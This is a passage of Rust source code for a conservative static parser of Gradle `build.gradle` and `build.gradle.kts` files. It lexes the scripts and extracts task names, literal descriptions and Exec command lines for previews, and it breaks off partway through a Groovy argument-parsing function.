//! Conservative static parser for Gradle task declarations in `build.gradle`
//! and `build.gradle.kts`.
//!
//! Recognizes static task declarations (`tasks.register`, `tasks.create`,
//! Kotlin `by tasks.registering` / `by tasks.creating`, Groovy `task`
//! declarations, and equivalents inside a top-level `tasks { ... }` block)
//! along with unambiguous literal `description` values and `Exec`
//! `commandLine` / `executable` + `args` or literal shell invocations for
//! X-Ray previews.
//!
//! Dynamic names, interpolated strings, concatenated expressions, comments,
//! non-task containers, control-flow branches, and helper definitions are
//! skipped rather than guessed.

use std::collections::BTreeSet;

use super::Recipe;
use super::scripts::PreviewStops;

/// Maximum nesting depth for interpolated `${ ... }` expressions in the lexer.
const MAX_INTERP_DEPTH: usize = 32;

/// Maximum nesting depth for generic `< ... >` type arguments.
const MAX_ANGLE_DEPTH: usize = 16;

/// Parses static Gradle task declarations from a `build.gradle` or
/// `build.gradle.kts` snapshot.
#[must_use]
pub(super) fn gradle(text: &str) -> Vec<Recipe> {
    let tokens = Lexer::new(text).lex();
    let mut parser = Parser::new(&tokens);
    parser.parse_scope(Scope::TopLevel, tokens.len());
    if parser.has_script_imports {
        for recipe in &mut parser.recipes {
            recipe.stops.mark(PreviewStops::IMPORTS);
        }
    }
    parser.recipes
}

// ---------------------------------------------------------------------------
// Lexer
// ---------------------------------------------------------------------------

#[derive(Debug, Clone, PartialEq, Eq)]
struct Token {
    kind: TokenKind,
    newline_before: bool,
}

#[derive(Debug, Clone, PartialEq, Eq)]
enum TokenKind {
    Ident(String),
    BacktickIdent(String),
    Str { value: String, dynamic: bool },
    LParen,
    RParen,
    LBrace,
    RBrace,
    LBracket,
    RBracket,
    LAngle,
    RAngle,
    Dot,
    Comma,
    Colon,
    DoubleColon,
    Semicolon,
    Eq,
    Arrow,
    LeftShift,
    At,
    Other(char),
}

impl Token {
    const fn ident_str(&self) -> Option<&str> {
        match &self.kind {
            TokenKind::Ident(s) => Some(s.as_str()),
            _ => None,
        }
    }

    fn is_ident(&self, expected: &str) -> bool {
        self.ident_str() == Some(expected)
    }

    const fn static_str(&self) -> Option<&str> {
        match &self.kind {
            TokenKind::Str {
                value,
                dynamic: false,
            } => Some(value.as_str()),
            _ => None,
        }
    }
}

struct Lexer {
    chars: Vec<char>,
    pos: usize,
}

impl Lexer {
    fn new(text: &str) -> Self {
        Self {
            chars: text.chars().collect(),
            pos: 0,
        }
    }

    fn peek(&self) -> Option<char> {
        self.chars.get(self.pos).copied()
    }

    fn peek_at(&self, offset: usize) -> Option<char> {
        self.pos
            .checked_add(offset)
            .and_then(|idx| self.chars.get(idx))
            .copied()
    }

    fn bump(&mut self) -> Option<char> {
        let ch = self.peek()?;
        self.pos = self.pos.saturating_add(1);
        Some(ch)
    }

    fn starts_with(&self, needle: &str) -> bool {
        needle
            .chars()
            .enumerate()
            .all(|(idx, ch)| self.peek_at(idx) == Some(ch))
    }

    fn lex(mut self) -> Vec<Token> {
        let mut out = Vec::new();
        let mut newline_before = true;

        if self.starts_with("#!") {
            self.skip_line();
        }

        while let Some(ch) = self.peek() {
            if ch == '\n' {
                self.bump();
                newline_before = true;
                continue;
            }
            if ch.is_whitespace() {
                self.bump();
                continue;
            }
            if self.starts_with("//") {
                self.skip_line();
                continue;
            }
            if self.starts_with("/*") {
                if self.skip_block_comment() {
                    newline_before = true;
                }
                continue;
            }

            let kind = self.next_token_kind(ch);
            out.push(Token {
                kind,
                newline_before,
            });
            newline_before = false;
        }
        out
    }

    fn next_token_kind(&mut self, ch: char) -> TokenKind {
        if self.starts_with("\"\"\"") {
            return self.lex_triple_double_string(0);
        }
        if self.starts_with("'''") {
            return self.lex_triple_single_string();
        }
        if self.starts_with("$/") {
            self.skip_dollar_slashy_string(0);
            return TokenKind::Str {
                value: String::new(),
                dynamic: true,
            };
        }
        match ch {
            '"' => self.lex_quoted_string('"', true, 0),
            '\'' => self.lex_quoted_string('\'', false, 0),
            '`' => self.lex_backtick_ident(),
            c if is_ident_start(c) => self.lex_ident(),
            _ => self.lex_punct(ch),
        }
    }

    fn lex_punct(&mut self, ch: char) -> TokenKind {
        if self.starts_with("::") {
            self.bump();
            self.bump();
            return TokenKind::DoubleColon;
        }
        if self.starts_with("->") {
            self.bump();
            self.bump();
            return TokenKind::Arrow;
        }
        if self.starts_with("<<") {
            self.bump();
            self.bump();
            return TokenKind::LeftShift;
        }
        if self.starts_with("==")
            || self.starts_with("!=")
            || self.starts_with("<=")
            || self.starts_with(">=")
            || self.starts_with("+=")
            || self.starts_with("-=")
            || self.starts_with("*=")
            || self.starts_with("/=")
            || self.starts_with("?.")
        {
            self.bump();
            self.bump();
            return TokenKind::Other(ch);
        }
        self.bump();
        match ch {
            '(' => TokenKind::LParen,
            ')' => TokenKind::RParen,
            '{' => TokenKind::LBrace,
            '}' => TokenKind::RBrace,
            '[' => TokenKind::LBracket,
            ']' => TokenKind::RBracket,
            '<' => TokenKind::LAngle,
            '>' => TokenKind::RAngle,
            '.' => TokenKind::Dot,
            ',' => TokenKind::Comma,
            ':' => TokenKind::Colon,
            ';' => TokenKind::Semicolon,
            '=' => TokenKind::Eq,
            '@' => TokenKind::At,
            other => TokenKind::Other(other),
        }
    }

    fn skip_line(&mut self) {
        while let Some(ch) = self.peek() {
            if ch == '\n' {
                break;
            }
            self.bump();
        }
    }

    /// Skips a `/* ... */` block comment. Supports Kotlin nested block comments
    /// and falls back to the first `*/` if an unclosed nested `/*` reaches EOF
    /// (as can happen in Groovy comments containing globs like `/* src/* */`).
    fn skip_block_comment(&mut self) -> bool {
        self.bump();
        self.bump();
        let mut depth: usize = 1;
        let mut saw_newline = false;
        let mut first_close: Option<(usize, bool)> = None;

        while let Some(ch) = self.peek() {
            if ch == '\n' {
                saw_newline = true;
                self.bump();
                continue;
            }
            if self.starts_with("/*") {
                self.bump();
                self.bump();
                depth = depth.saturating_add(1);
                continue;
            }
            if self.starts_with("*/") {
                self.bump();
                self.bump();
                depth = depth.saturating_sub(1);
                if first_close.is_none() {
                    first_close = Some((self.pos, saw_newline));
                }
                if depth == 0 {
                    return saw_newline;
                }
                continue;
            }
            self.bump();
        }

        if let Some((pos, had_nl)) = first_close {
            self.pos = pos;
            return had_nl;
        }
        saw_newline
    }

    fn lex_ident(&mut self) -> TokenKind {
        let mut ident = String::new();
        while let Some(ch) = self.peek() {
            if is_ident_continue(ch) {
                ident.push(ch);
                self.bump();
            } else {
                break;
            }
        }
        TokenKind::Ident(ident)
    }

    fn lex_backtick_ident(&mut self) -> TokenKind {
        self.bump();
        let start = self.pos;
        let mut ident = String::new();
        while let Some(ch) = self.peek() {
            if ch == '`' {
                self.bump();
                if !ident.is_empty() {
                    return TokenKind::BacktickIdent(ident);
                }
                return TokenKind::Other('`');
            }
            if ch == '\n' || ch == '\r' {
                break;
            }
            ident.push(ch);
            self.bump();
        }
        self.pos = start;
        TokenKind::Other('`')
    }

    fn lex_quoted_string(&mut self, quote: char, interpolate: bool, depth: usize) -> TokenKind {
        self.bump();
        let mut value = String::new();
        let mut dynamic = false;
        let mut closed = false;

        while let Some(ch) = self.peek() {
            if ch == quote {
                self.bump();
                closed = true;
                break;
            }
            if ch == '\n' || ch == '\r' {
                break;
            }
            if ch == '\\' {
                self.bump();
                if let Some(decoded) = self.lex_escape() {
                    value.push(decoded);
                } else {
                    dynamic = true;
                }
                continue;
            }
            if interpolate && ch == '$' {
                self.bump();
                if self.peek() == Some('{') {
                    dynamic = true;
                    self.bump();
                    self.skip_interpolated_brace(depth);
                } else if self.peek().is_some_and(is_ident_start) {
                    dynamic = true;
                } else {
                    value.push('$');
                }
                continue;
            }
            value.push(ch);
            self.bump();
        }

        if !closed {
            dynamic = true;
        }
        TokenKind::Str { value, dynamic }
    }

    fn lex_triple_double_string(&mut self, depth: usize) -> TokenKind {
        self.bump();
        self.bump();
        self.bump();
        let mut value = String::new();
        let mut dynamic = false;
        let mut closed = false;

        while let Some(ch) = self.peek() {
            if self.starts_with("\"\"\"") {
                while self.peek_at(3) == Some('"') {
                    value.push('"');
                    self.bump();
                }
                self.bump();
                self.bump();
                self.bump();
                closed = true;
                break;
            }
            if ch == '\\' && matches!(self.peek_at(1), Some('$' | '"')) {
                // Ambiguous between Kotlin raw string (literal backslash) and
                // Groovy GString escape: skip conservatively as dynamic.
                dynamic = true;
                self.bump();
                self.bump();
                continue;
            }
            if ch == '$' {
                self.bump();
                if self.peek() == Some('{') {
                    dynamic = true;
                    self.bump();
                    self.skip_interpolated_brace(depth);
                } else if self.peek().is_some_and(is_ident_start) {
                    dynamic = true;
                } else {
                    value.push('$');
                }
                continue;
            }
            value.push(ch);
            self.bump();
        }

        if !closed {
            dynamic = true;
        }
        TokenKind::Str { value, dynamic }
    }

    fn lex_triple_single_string(&mut self) -> TokenKind {
        self.bump();
        self.bump();
        self.bump();
        let mut value = String::new();
        let mut dynamic = false;
        let mut closed = false;

        while let Some(ch) = self.peek() {
            if self.starts_with("'''") {
                self.bump();
                self.bump();
                self.bump();
                closed = true;
                break;
            }
            if ch == '\\' {
                self.bump();
                if let Some(decoded) = self.lex_escape() {
                    value.push(decoded);
                } else {
                    dynamic = true;
                }
                continue;
            }
            value.push(ch);
            self.bump();
        }

        if !closed {
            dynamic = true;
        }
        TokenKind::Str { value, dynamic }
    }

    fn skip_dollar_slashy_string(&mut self, depth: usize) {
        self.bump();
        self.bump();
        while let Some(ch) = self.peek() {
            if self.starts_with("/$") {
                self.bump();
                self.bump();
                return;
            }
            if ch == '$' {
                self.bump();
                if matches!(self.peek(), Some('$' | '/')) {
                    self.bump();
                } else if self.peek() == Some('{') {
                    self.bump();
                    self.skip_interpolated_brace(depth);
                }
                continue;
            }
            self.bump();
        }
    }

    fn skip_interpolated_brace(&mut self, depth: usize) {
        if depth >= MAX_INTERP_DEPTH {
            return;
        }
        let next_depth = depth.saturating_add(1);
        let mut braces: usize = 1;
        while let Some(ch) = self.peek() {
            if self.starts_with("//") {
                self.skip_line();
                continue;
            }
            if self.starts_with("/*") {
                let _ = self.skip_block_comment();
                continue;
            }
            if self.starts_with("\"\"\"") {
                let _ = self.lex_triple_double_string(next_depth);
                continue;
            }
            if self.starts_with("'''") {
                let _ = self.lex_triple_single_string();
                continue;
            }
            match ch {
                '"' => {
                    let _ = self.lex_quoted_string('"', true, next_depth);
                }
                '\'' => {
                    let _ = self.lex_quoted_string('\'', false, next_depth);
                }
                '{' => {
                    self.bump();
                    braces = braces.saturating_add(1);
                }
                '}' => {
                    self.bump();
                    braces = braces.saturating_sub(1);
                    if braces == 0 {
                        return;
                    }
                }
                _ => {
                    self.bump();
                }
            }
        }
    }

    fn lex_escape(&mut self) -> Option<char> {
        match self.bump()? {
            '"' => Some('"'),
            '\'' => Some('\''),
            '\\' => Some('\\'),
            '$' => Some('$'),
            'n' => Some('\n'),
            'r' => Some('\r'),
            't' => Some('\t'),
            'b' => Some('\u{0008}'),
            'f' => Some('\u{000C}'),
            'u' => {
                let mut code: u32 = 0;
                for _ in 0..4 {
                    let digit = self.bump()?.to_digit(16)?;
                    code = code.checked_mul(16)?.checked_add(digit)?;
                }
                char::from_u32(code)
            }
            _ => None,
        }
    }
}

const fn is_ident_start(ch: char) -> bool {
    ch.is_ascii_alphabetic() || ch == '_'
}

const fn is_ident_continue(ch: char) -> bool {
    ch.is_ascii_alphanumeric() || ch == '_'
}

// ---------------------------------------------------------------------------
// Parser
// ---------------------------------------------------------------------------

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum Scope<'a> {
    TopLevel,
    TasksBlock { receiver: Option<&'a str> },
}

#[derive(Debug, Clone, Copy, Default, PartialEq, Eq)]
enum TaskType {
    #[default]
    Default,
    Exec,
    JavaExec,
}

#[derive(Debug, Default)]
struct ExecSpec {
    executable: Option<String>,
    args: Vec<String>,
    tainted: bool,
}

impl ExecSpec {
    fn set_command_line(&mut self, words: Option<Vec<String>>) {
        match words {
            Some(mut list) if !list.is_empty() => {
                let exe = list.remove(0);
                if exe.is_empty() {
                    self.tainted = true;
                } else {
                    self.executable = Some(exe);
                    self.args = list;
                }
            }
            _ => {
                self.tainted = true;
            }
        }
    }

    fn set_executable(&mut self, exe: Option<String>) {
        match exe {
            Some(exe) if !exe.is_empty() => {
                self.executable = Some(exe);
            }
            _ => {
                self.tainted = true;
            }
        }
    }

    fn set_args(&mut self, args: Option<Vec<String>>, replace: bool) {
        match args {
            Some(list) => {
                if replace {
                    self.args = list;
                } else {
                    self.args.extend(list);
                }
            }
            None => {
                self.tainted = true;
            }
        }
    }

    fn render(self) -> Option<String> {
        if self.tainted {
            return None;
        }
        let exe = self.executable?;
        if exe.is_empty() {
            return None;
        }
        let mut argv = Vec::with_capacity(self.args.len().saturating_add(1));
        argv.push(exe);
        argv.extend(self.args);
        format_argv(&argv)
    }
}

#[derive(Debug, Default)]
struct TaskBody {
    description: Option<String>,
    description_tainted: bool,
    exec_spec: ExecSpec,
    extra_commands: Vec<String>,
    stops: PreviewStops,
}

impl TaskBody {
    fn into_recipe(mut self, name: String) -> Recipe {
        let description = if self.description_tainted {
            None
        } else {
            self.description
        };
        if self.exec_spec.tainted {
            self.stops.mark(PreviewStops::RUNNER_EXPANSION);
        }
        let mut commands = Vec::new();
        if let Some(cmd) = self.exec_spec.render() {
            commands.push(cmd);
        }
        commands.extend(self.extra_commands);
        let script = (!commands.is_empty()).then(|| commands.join("\n"));
        Recipe {
            args: vec![name],
            description,
            script,
            stops: self.stops,
        }
    }
}

struct Parser<'a> {
    tokens: &'a [Token],
    pos: usize,
    seen: BTreeSet<String>,
    recipes: Vec<Recipe>,
    has_script_imports: bool,
}

impl<'a> Parser<'a> {
    const fn new(tokens: &'a [Token]) -> Self {
        Self {
            tokens,
            pos: 0,
            seen: BTreeSet::new(),
            recipes: Vec::new(),
            has_script_imports: false,
        }
    }

    fn peek(&self, limit: usize) -> Option<&'a Token> {
        (self.pos < limit)
            .then(|| self.tokens.get(self.pos))
            .flatten()
    }

    fn peek_at(&self, offset: usize, limit: usize) -> Option<&'a Token> {
        let idx = self.pos.checked_add(offset)?;
        (idx < limit).then(|| self.tokens.get(idx)).flatten()
    }

    fn bump(&mut self, limit: usize) -> Option<&'a Token> {
        let tok = self.peek(limit)?;
        self.pos = self.pos.saturating_add(1);
        Some(tok)
    }

    fn push_recipe(&mut self, name: String, body: TaskBody) {
        if !is_valid_task_name(&name) || !self.seen.insert(name.clone()) {
            return;
        }
        self.recipes.push(body.into_recipe(name));
    }

    /// Parses task declarations in either script top-level scope or inside a
    /// `tasks { ... }` block.
    fn parse_scope(&mut self, scope: Scope<'a>, limit: usize) {
        while self.pos < limit {
            self.skip_leading_trivia(limit);
            let Some(tok) = self.peek(limit) else {
                break;
            };
            let start = self.pos;

            if matches!(
                tok.ident_str(),
                Some("fun" | "class" | "interface" | "object" | "enum" | "annotation")
            ) {
                self.skip_decl_with_body(limit);
            } else if matches!(tok.ident_str(), Some("import" | "package")) {
                self.skip_statement(limit);
            } else if scope == Scope::TopLevel && self.try_parse_apply_from(limit) {
                // Handled.
            } else if is_control_keyword(tok) {
                self.skip_control_statement(limit);
            } else if matches!(tok.ident_str(), Some("val" | "var" | "def")) {
                self.parse_variable_decl(scope, limit);
            } else if self.try_parse_typed_groovy_var_decl(scope, limit)
                || self.try_parse_tasks_block(scope, limit)
                || self.try_parse_container_call(scope, limit)
                || self.try_parse_groovy_task(scope, limit)
            {
                // Handled.
            } else {
                self.skip_statement(limit);
            }

            if self.pos == start {
                self.pos = self.pos.saturating_add(1);
            }
        }
    }

    /// Detects top-level `apply(from = ...)` / `apply(from: ...)` / `apply from: ...`
    /// script plugin imports.
    fn try_parse_apply_from(&mut self, limit: usize) -> bool {
        if !self.peek(limit).is_some_and(|t| t.is_ident("apply")) {
            return false;
        }
        let saved = self.pos;
        self.bump(limit);
        let (is_from, consumed_call) = if self
            .peek(limit)
            .is_some_and(|t| t.kind == TokenKind::LParen)
        {
            let matched = self
                .take_balanced(&TokenKind::LParen, &TokenKind::RParen, limit)
                .is_some_and(|(open, close)| {
                    split_top_level_args(self.tokens, open, close)
                        .into_iter()
                        .any(|(start, end)| {
                            split_named_arg(self.tokens, start, end)
                                .is_some_and(|(key, _, _)| key == "from")
                        })
                });
            (matched, true)
        } else {
            let matched = self
                .peek(limit)
                .is_some_and(|t| !t.newline_before && t.is_ident("from"))
                && self
                    .peek_at(1, limit)
                    .is_some_and(|t| matches!(t.kind, TokenKind::Colon | TokenKind::Eq));
            (matched, false)
        };
        if is_from {
            self.has_script_imports = true;
            if !consumed_call {
                self.skip_statement(limit);
            }
            true
        } else {
            self.pos = saved;
            false
        }
    }

    fn skip_leading_trivia(&mut self, limit: usize) {
        while let Some(tok) = self.peek(limit) {
            if tok.kind == TokenKind::Semicolon {
                self.bump(limit);
                continue;
            }
            if tok.kind == TokenKind::At {
                self.bump(limit);
                self.skip_qualified_ident(limit);
                if self
                    .peek(limit)
                    .is_some_and(|t| t.kind == TokenKind::LParen)
                {
                    let _ = self.take_balanced(&TokenKind::LParen, &TokenKind::RParen, limit);
                }
                continue;
            }
            if matches!(
                tok.ident_str(),
                Some(
                    "private"
                        | "internal"
                        | "public"
                        | "protected"
                        | "final"
                        | "open"
                        | "abstract"
                        | "sealed"
                        | "data"
                        | "override"
                        | "inline"
                        | "suspend"
                        | "static"
                )
            ) {
                self.bump(limit);
                continue;
            }
            break;
        }
    }

    fn parse_variable_decl(&mut self, scope: Scope<'a>, limit: usize) {
        let Some(kw) = self.bump(limit) else {
            return;
        };
        let is_val = kw.is_ident("val");

        let name = if let Some(TokenKind::Ident(s) | TokenKind::BacktickIdent(s)) =
            self.peek(limit).map(|t| &t.kind)
        {
            let s = s.clone();
            self.bump(limit);
            s
        } else {
            self.skip_statement(limit);
            return;
        };

        // Optional Kotlin type annotation `: TaskProvider<Exec>`.
        if self.peek(limit).is_some_and(|t| t.kind == TokenKind::Colon) {
            self.bump(limit);
            self.skip_type_annotation(limit);
        }

        if is_val && self.peek(limit).is_some_and(|t| t.is_ident("by")) {
            self.bump(limit);
            if !self.try_parse_kotlin_delegate(scope, name, limit) {
                self.skip_statement(limit);
            }
            return;
        }

        if self.peek(limit).is_some_and(|t| t.kind == TokenKind::Eq) {
            self.bump(limit);
            if self.try_parse_container_call(scope, limit)
                || self.try_parse_groovy_task_call_only(scope, limit)
            {
                return;
            }
        }
        self.skip_statement(limit);
    }

    /// Handles Groovy typed declarations such as
    /// `TaskProvider<Exec> run = tasks.register('run', Exec) { ... }`.
    fn try_parse_typed_groovy_var_decl(&mut self, scope: Scope<'a>, limit: usize) -> bool {
        let saved = self.pos;
        if !self.skip_qualified_ident(limit) {
            return false;
        }
        if self
            .peek(limit)
            .is_some_and(|t| t.kind == TokenKind::LAngle)
            && !self.skip_angle_type(limit)
        {
            self.pos = saved;
            return false;
        }
        let Some(var_tok) = self.peek(limit) else {
            self.pos = saved;
            return false;
        };
        if var_tok.newline_before || !matches!(var_tok.kind, TokenKind::Ident(_)) {
            self.pos = saved;
            return false;
        }
        self.bump(limit);
        if !self.peek(limit).is_some_and(|t| t.kind == TokenKind::Eq) {
            self.pos = saved;
            return false;
        }
        self.bump(limit);
        if self.try_parse_container_call(scope, limit)
            || self.try_parse_groovy_task_call_only(scope, limit)
        {
            return true;
        }
        self.skip_statement(limit);
        true
    }

    /// Parses `val foo by [project.|this.][tasks.]registering[(Exec::class)] [{ ... }]`
    /// and `by ...creating`.
    fn try_parse_kotlin_delegate(&mut self, scope: Scope<'a>, name: String, limit: usize) -> bool {
        let saved = self.pos;
        if !self.consume_task_container_prefix(scope, limit) {
            self.pos = saved;
            return false;
        }
        let Some(method) = self.peek(limit) else {
            self.pos = saved;
            return false;
        };
        if !matches!(method.ident_str(), Some("registering" | "creating")) {
            self.pos = saved;
            return false;
        }
        self.bump(limit);

        let mut task_type = TaskType::Default;
        let mut body_range: Option<(usize, usize)> = None;

        if self
            .peek(limit)
            .is_some_and(|t| t.kind == TokenKind::LParen)
        {
            let Some((open, close)) =
                self.take_balanced(&TokenKind::LParen, &TokenKind::RParen, limit)
            else {
                return true;
            };
            let args = split_top_level_args(self.tokens, open, close);
            if let Some(first) = args.first() {
                task_type = classify_type_expr(self.tokens, first.0, first.1);
            }
            if let Some(last) = args.last() {
                body_range = extract_closure_arg(self.tokens, last.0, last.1);
            }
        }

        if let Some(range) = self.try_take_trailing_block(limit) {
            body_range = Some(range);
        }

        let mut body = TaskBody::default();
        if let Some((b_start, b_end)) = body_range {
            self.parse_task_body(b_start, b_end, task_type, &mut body);
        }
        self.parse_chained_task_blocks(task_type, &mut body, limit);
        self.push_recipe(name, body);
        true
    }

    /// Parses top-level `tasks { ... }`, `project.tasks { ... }`,
    /// `tasks.apply { ... }`, `tasks.with { ... }`, or `tasks.run { ... }`.
    fn try_parse_tasks_block(&mut self, scope: Scope<'a>, limit: usize) -> bool {
        if scope != Scope::TopLevel {
            return false;
        }
        let saved = self.pos;
        self.skip_optional_project_prefix(limit);
        if !self.peek(limit).is_some_and(|t| t.is_ident("tasks")) {
            self.pos = saved;
            return false;
        }
        self.bump(limit);

        if self.peek(limit).is_some_and(|t| t.kind == TokenKind::Dot) {
            self.bump(limit);
            if self
                .peek(limit)
                .is_some_and(|t| matches!(t.ident_str(), Some("apply" | "with" | "run")))
            {
                self.bump(limit);
            } else {
                self.pos = saved;
                return false;
            }
        }

        let Some((open, close)) = self.try_take_trailing_block(limit) else {
            self.pos = saved;
            return false;
        };

        let saved_after = self.pos;
        self.pos = open;
        let receiver = self.parse_lambda_param(close);
        self.parse_scope(Scope::TasksBlock { receiver }, close);
        self.pos = saved_after;
        true
    }

    /// Parses `tasks.register(...)`, `tasks.create(...)`, and bare
    /// `register(...)` / `create(...)` inside `tasks { ... }`.
    fn try_parse_container_call(&mut self, scope: Scope<'a>, limit: usize) -> bool {
        let saved = self.pos;
        if !self.consume_task_container_prefix(scope, limit) {
            self.pos = saved;
            return false;
        }
        let Some(method_tok) = self.peek(limit) else {
            self.pos = saved;
            return false;
        };
        let is_create = match method_tok.ident_str() {
            Some("register") => false,
            Some("create") => true,
            _ => {
                self.pos = saved;
                return false;
            }
        };
        self.bump(limit);

        let task_type = if self
            .peek(limit)
            .is_some_and(|t| t.kind == TokenKind::LAngle)
        {
            let type_start = self.pos.saturating_add(1);
            if !self.skip_angle_type(limit) {
                self.pos = saved;
                return false;
            }
            let type_end = self.pos.saturating_sub(1);
            classify_type_expr(self.tokens, type_start, type_end)
        } else {
            TaskType::Default
        };

        let parsed = if self
            .peek(limit)
            .is_some_and(|t| t.kind == TokenKind::LParen)
        {
            let Some((open, close)) =
                self.take_balanced(&TokenKind::LParen, &TokenKind::RParen, limit)
            else {
                return true;
            };
            self.parse_register_args(open, close, task_type, is_create)
        } else {
            self.parse_parenless_register_args(task_type, is_create, limit)
        };

        let body_range = self.try_take_trailing_block(limit).or(parsed.body_range);

        let mut body = TaskBody {
            description: parsed.map_description,
            description_tainted: parsed.map_description_tainted,
            stops: if parsed.map_has_deps {
                PreviewStops::UNRESOLVED
            } else {
                PreviewStops::default()
            },
            ..TaskBody::default()
        };
        if let Some((b_start, b_end)) = body_range {
            self.parse_task_body(b_start, b_end, parsed.task_type, &mut body);
        }
        self.parse_chained_task_blocks(parsed.task_type, &mut body, limit);

        if let Some(name) = parsed.name {
            self.push_recipe(name, body);
        }
        true
    }

    fn parse_register_args(
        &self,
        open: usize,
        close: usize,
        initial_type: TaskType,
        allow_map_name: bool,
    ) -> ParsedCallArgs {
        let mut out = ParsedCallArgs {
            task_type: initial_type,
            ..ParsedCallArgs::default()
        };
        let args = split_top_level_args(self.tokens, open, close);
        let mut positional_idx: usize = 0;

        for (arg_start, arg_end) in args {
            if let Some((key, val_start, val_end)) =
                split_map_entry(self.tokens, arg_start, arg_end)
            {
                apply_map_option(
                    self.tokens,
                    key,
                    val_start,
                    val_end,
                    allow_map_name,
                    &mut out,
                );
                continue;
            }
            if let Some(range) = extract_closure_arg(self.tokens, arg_start, arg_end) {
                out.body_range = Some(range);
                continue;
            }
            if positional_idx == 0 {
                // Support Kotlin named argument `name = "foo"` or positional `"foo"`.
                let name_start = strip_named_arg_eq(self.tokens, arg_start, arg_end, "name");
                out.name = single_static_string(self.tokens, name_start, arg_end);
            } else if positional_idx == 1 && out.task_type == TaskType::Default {
                let type_start = strip_named_arg_eq(self.tokens, arg_start, arg_end, "type");
                out.task_type = classify_type_expr(self.tokens, type_start, arg_end);
            }
            positional_idx = positional_idx.saturating_add(1);
        }
        out
    }

    fn parse_parenless_register_args(
        &mut self,
        initial_type: TaskType,
        allow_map_name: bool,
        limit: usize,
    ) -> ParsedCallArgs {
        let Some(first) = self.peek(limit) else {
            return ParsedCallArgs {
                task_type: initial_type,
                ..ParsedCallArgs::default()
            };
        };
        if first.newline_before {
            return ParsedCallArgs {
                task_type: initial_type,
                ..ParsedCallArgs::default()
            };
        }
        let end = self.find_groovy_arg_list_end(limit);
        let start = self.pos;
        self.pos = end;
        self.parse_register_args(start, end, initial_type, allow_map_name)
    }

    /// Parses Groovy `task ...` declarations at top-level.
    fn try_parse_groovy_task(&mut self, scope: Scope<'a>, limit: usize) -> bool {
        if scope != Scope::TopLevel {
            return false;
        }
        let saved = self.pos;
        self.skip_optional_project_prefix(limit);
        if !self.peek(limit).is_some_and(|t| t.is_ident("task")) {
            self.pos = saved;
            return false;
        }
        self.bump(limit);

        // `task('foo', ...)` / `task(type: Exec, 'foo')`
        if self
            .peek(limit)
            .is_some_and(|t| t.kind == TokenKind::LParen)
        {
            return self.finish_groovy_task_parens(limit);
        }

        // Everything else in Groovy `task` shorthand requires an argument on the
        // same line (`task foo`, `task 'foo'`, `task type: Exec, 'foo'`).
        let Some(next) = self.peek(limit) else {
            self.pos = saved;
            return false;
        };
        if next.newline_before {
            self.pos = saved;
            return false;
        }

        match &next.kind {
            TokenKind::Str { .. } => self.finish_groovy_task_parenless_args(limit),
            TokenKind::Ident(ident) if !is_disallowed_task_ident(ident) => {
                // `task type: Exec, 'foo'` (map arg first on same line)
                if self
                    .peek_at(1, limit)
                    .is_some_and(|t| t.kind == TokenKind::Colon)
                {
                    return self.finish_groovy_task_parenless_args(limit);
                }
                self.finish_groovy_task_bare_ident(saved, limit)
            }
            _ => {
                self.pos = saved;
                false
            }
        }
    }

    /// Parses `task('foo', ...)` when used on the RHS of an assignment.
    fn try_parse_groovy_task_call_only(&mut self, scope: Scope<'a>, limit: usize) -> bool {
        if scope != Scope::TopLevel {
            return false;
        }
        let saved = self.pos;
        self.skip_optional_project_prefix(limit);
        if !self.peek(limit).is_some_and(|t| t.is_ident("task")) {
            self.pos = saved;
            return false;
        }
        self.bump(limit);
        if !self
            .peek(limit)
            .is_some_and(|t| t.kind == TokenKind::LParen)
        {
            self.pos = saved;
            return false;
        }
        self.finish_groovy_task_parens(limit)
    }

    fn finish_groovy_task_parens(&mut self, limit: usize) -> bool {
        let Some((open, close)) = self.take_balanced(&TokenKind::LParen, &TokenKind::RParen, limit)
        else {
            return true;
        };
        let mut parsed = self.parse_groovy_task_args(open, close);
        if let Some(trailing) = self.try_take_trailing_block(limit) {
            parsed.body_range = Some(trailing);
        }
        self.emit_groovy_task(parsed, false, limit);
        true
    }

    fn finish_groovy_task_parenless_args(&mut self, limit: usize) -> bool {
        let start = self.pos;
        let end = self.find_groovy_arg_list_end(limit);
        self.pos = end;
        let mut parsed = self.parse_groovy_task_args(start, end);
        let is_left_shift = if self
            .peek(limit)
            .is_some_and(|t| !t.newline_before && t.kind == TokenKind::LeftShift)
        {
            self.bump(limit);
            true
        } else {
            false
        };
        if let Some(trailing) = self.try_take_trailing_block(limit) {
            parsed.body_range = Some(trailing);
        }
        self.emit_groovy_task(parsed, is_left_shift, limit);
        true
    }

    fn finish_groovy_task_bare_ident(&mut self, saved: usize, limit: usize) -> bool {
        let Some(name_tok) = self.bump(limit) else {
            self.pos = saved;
            return false;
        };
        let Some(name) = name_tok.ident_str().map(str::to_owned) else {
            self.pos = saved;
            return false;
        };

        let mut parsed = ParsedCallArgs {
            name: Some(name),
            ..ParsedCallArgs::default()
        };

        // Optional Groovy map options: `task foo(type: Exec, description: '...')`
        if self
            .peek(limit)
            .is_some_and(|t| !t.newline_before && t.kind == TokenKind::LParen)
        {
            let Some((open, close)) =
                self.take_balanced(&TokenKind::LParen, &TokenKind::RParen, limit)
            else {
                return true;
            };
            let args = split_top_level_args(self.tokens, open, close);
            if args.is_empty()
                || !args
                    .iter()
                    .all(|&(s, e)| split_map_entry(self.tokens, s, e).is_some())
            {
                self.pos = saved;
                return false;
            }
            for (s, e) in args {
                if let Some((key, vs, ve)) = split_map_entry(self.tokens, s, e) {
                    apply_map_option(self.tokens, key, vs, ve, false, &mut parsed);
                }
            }
        }

        // Check what follows `task foo[(...)]`: must be `{`, `<< {`, `;`, newline, or EOF.
        let mut is_left_shift = false;
        if let Some(after) = self.peek(limit)
            && !after.newline_before
        {
            match after.kind {
                TokenKind::LBrace => {
                    parsed.body_range = self.try_take_trailing_block(limit);
                }
                TokenKind::LeftShift => {
                    self.bump(limit);
                    if let Some(range) = self.try_take_trailing_block(limit) {
                        parsed.body_range = Some(range);
                        is_left_shift = true;
                    } else {
                        self.pos = saved;
                        return false;
                    }
                }
                TokenKind::Semicolon => {}
                _ => {
                    // Reject `task foo = bar`, `task foo + bar`, `task foo.bar`, etc.
                    self.pos = saved;
                    return false;
                }
            }
        }

        self.emit_groovy_task(parsed, is_left_shift, limit);
        true
    }

    fn parse_groovy_task_args(&self, open: usize, close: usize) -> ParsedCallArgs {
        let mut out = ParsedCallArgs::default();
        let args = split_top_level_args(self.tokens, open, close);
        let mut saw_positional = false;

        for (arg_start, arg_end) in args {
